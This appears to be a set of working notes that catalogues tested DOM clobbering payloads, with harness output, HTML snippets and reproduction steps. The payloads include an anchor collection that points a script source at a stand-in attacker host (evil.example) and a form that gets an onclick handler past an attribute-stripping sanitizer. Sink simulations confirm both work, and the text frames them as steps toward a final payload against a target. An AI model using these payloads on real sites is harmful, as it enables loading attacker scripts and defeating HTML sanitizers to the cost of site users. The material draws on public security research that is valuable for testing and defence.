# Tested DOM clobbering payloads

Run on Chromium in this workspace with a local harness: one `srcdoc` iframe per
payload, each read from its own `contentWindow`. Results are the actual values
returned by the harness, not expectations.

## Harness result

```json
{
 "anchor_collection": {"win": "object", "len": 2, "url": "file://evil.example/evil.js", "first": "A"},
 "form_input": {"win": "object", "urlTag": "INPUT", "value": "/safe.js", "str": "[object HTMLInputElement]"},
 "form_attrs": {"tag": "INPUT", "isNamed": false},
 "html_id": {"tag": "HTML", "text": "original\nclobbered"},
 "html_class": {"tag": "HTML", "text": "original\nclobbered"},
 "img_name": {"win": "object", "tag": "IMG", "src": ".../x.png"},
 "radio_list": {"tag": "RadioNodeList", "len": 2, "value": ""},
 "body_id": {"tag": "BODY", "text": "original\nclobbered"}
}
```

## Payloads

### 1. Anchor collection, string URL

```html
<a id=someObject></a><a id=someObject name=url href="//evil.example/evil.js"></a>
```

- `window.someObject` is an HTMLCollection with `length` 2.
- `window.someObject.url` is the second anchor.
- `String(window.someObject.url)` returns the href. In a local `file://` test it
  resolved to `file://evil.example/evil.js`; over HTTP it resolves to the
  attacker scheme and host.

Use when the sink does `script.src = someObject.url` or similar string
coercion. This is the classic payload from PortSwigger.

### 2. Form input, `.value` URL

```html
<form id=cfg><input name=url value="/safe.js"></form>
```

- `window.cfg` is the form.
- `cfg.url` is the INPUT element, and `cfg.url.value` is `/safe.js`.
- `String(cfg.url)` is `[object HTMLInputElement]`, not the value.

Use only when the sink reads `.value`. A concatenation sink gets the object
string and fails.

### 3. Attribute filter bypass

```html
<form id=attrs onclick=alert(1)><input name=attributes></form>
```

- `document.getElementById('attrs').attributes` is the INPUT, not a
  NamedNodeMap; `instanceof NamedNodeMap` is false and `length` is undefined.
- A filter that loops `for (i=0; i<element.attributes.length; i++)` never runs,
  so the form's `onclick` survives.

The handler belongs on the form. Putting it on the input named `attributes`
lets the filter process that input separately.

### 4. `getElementById` override

```html
<div id=cdnDomain>original</div>
<html id=cdnDomain>clobbered</html>
```

- `document.getElementById('cdnDomain')` returns the HTML element.
- The HTML element wraps the document, so `innerText` returned
  `original\nclobbered` in the test.

Hide competing text before relying on `innerText`:

```html
<div style=display:none id=cdnDomain>original</div>
<p>other text</p>
<html id=cdnDomain>clobbered</html>
<style>p{display:none}</style>
```

With that CSS, the same test returned `innerText` exactly `clobbered`, while
`textContent` was `originalexisting textclobberedp{display:none}`. Only
`innerText` respects the hiding; a sink that reads `textContent` still sees the
hidden original and the style text.

This is the service-worker host clobber from the PortSwigger research: the page
reads the `innerText` of the element and passes it to the SW registration or
`importScripts`.

### 5. `querySelector` override

```html
<div class=target>original</div>
<html class=target>clobbered</html>
```

- `document.querySelector('.target')` returns the HTML element.
- Same wrapping caveat: hide other visible text with CSS.

### 6. Named image global

```html
<img name=config src=x.png>
```

- `window.config` is the IMG element (an object, always truthy).
- `config.src` resolves to an absolute URL.

Useful when the code checks `if (window.config)` or reads `config.src`.

### 7. RadioNodeList

```html
<form id=x><input type=radio name=y value=1><input type=radio name=y value=2></form>
```

- `x.y` is a RadioNodeList with `length` 2.
- `.value` is the checked radio's value; empty when none is checked.

Useful when the code expects a string and receives the list, or checks
`.length`.

## Sink and filter simulation

Two end-to-end checks on the same harness:

- Sink: `const s = document.createElement('script'); s.src = window.obj.url;`
  produced `s.src = file://evil.example/x.js` in the local file test. Over HTTP
  the scheme is the page's, so the attacker host is reached.
- Filter: a loop over `el.attributes` that removes `on*` attributes left
  `form.getAttribute('onclick')` as `alert(1)` on the clobbered form, because
  `form.attributes` resolved to the input named `attributes`, whose `length` is
  undefined and whose own attributes contain no handler.

## Filter notes

- An empty element is still truthy; a clobbered boolean flag flips code paths.
- A collection length of 2 passes `if (x.length)`; an input with undefined
  `length` fails `i < x.length`, which is the loop bypass.
- `id` creates named access on `window` for any element; `name` does so for
  listed elements and `img`/`a`/`object`.
- Reparenting: the parser may move an injected `<html>` or `<body>`. Always
  confirm with `getElementById` and read `tagName` before building the final
  payload.

## Reproduce

Create one HTML file with an iframe per payload using `srcdoc`, then read
`iframe.contentWindow.eval(...)` from the parent. Serving it over HTTP is closer
to the target than `file://`, especially for scheme-relative hrefs.
